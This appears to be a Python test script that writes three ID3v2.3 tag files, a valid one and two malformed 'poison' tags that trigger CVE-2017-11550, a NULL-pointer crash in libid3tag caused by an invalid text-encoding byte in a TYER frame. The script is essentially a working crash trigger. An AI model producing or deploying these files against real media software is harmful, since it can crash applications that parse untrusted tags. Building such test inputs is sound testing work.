"""Write ID3v2.3 test tags: good.id3 (valid), poison.id3 (CVE-2017-11550 trigger) and
big_poison.id3 (the same trigger behind a 6,000-byte title, larger than a 2 KB receive buffer).

The poison tag has a TYER frame whose text-encoding byte is 0x05, which no encoding
uses. id3_parse_string() returns NULL and id3_compat_fixup() hands it to
id3_ucs4_length(), which dereferences it.
"""

import struct
import sys


def frame(fid: bytes, data: bytes) -> bytes:
    return fid + struct.pack(">I", len(data)) + b"\x00\x00" + data


def tag(frames: bytes) -> bytes:
    size = len(frames)
    syncsafe = bytes([(size >> 21) & 0x7F, (size >> 14) & 0x7F, (size >> 7) & 0x7F, size & 0x7F])
    return b"ID3\x03\x00\x00" + syncsafe + frames


out = sys.argv[1] if len(sys.argv) > 1 else "."
good = tag(frame(b"TIT2", b"\x00Night Drive") + frame(b"TYER", b"\x002017"))
poison = tag(frame(b"TIT2", b"\x00Night Drive") + frame(b"TYER", b"\x052017"))
big_poison = tag(frame(b"TIT2", b"\x00" + b"N" * 6000) + frame(b"TYER", b"\x052017"))
with open(f"{out}/good.id3", "wb") as f:
    f.write(good)
with open(f"{out}/poison.id3", "wb") as f:
    f.write(poison)
with open(f"{out}/big_poison.id3", "wb") as f:
    f.write(big_poison)
print(
    f"good.id3 {len(good)} bytes, poison.id3 {len(poison)} bytes, big_poison.id3 {len(big_poison)} bytes"
)
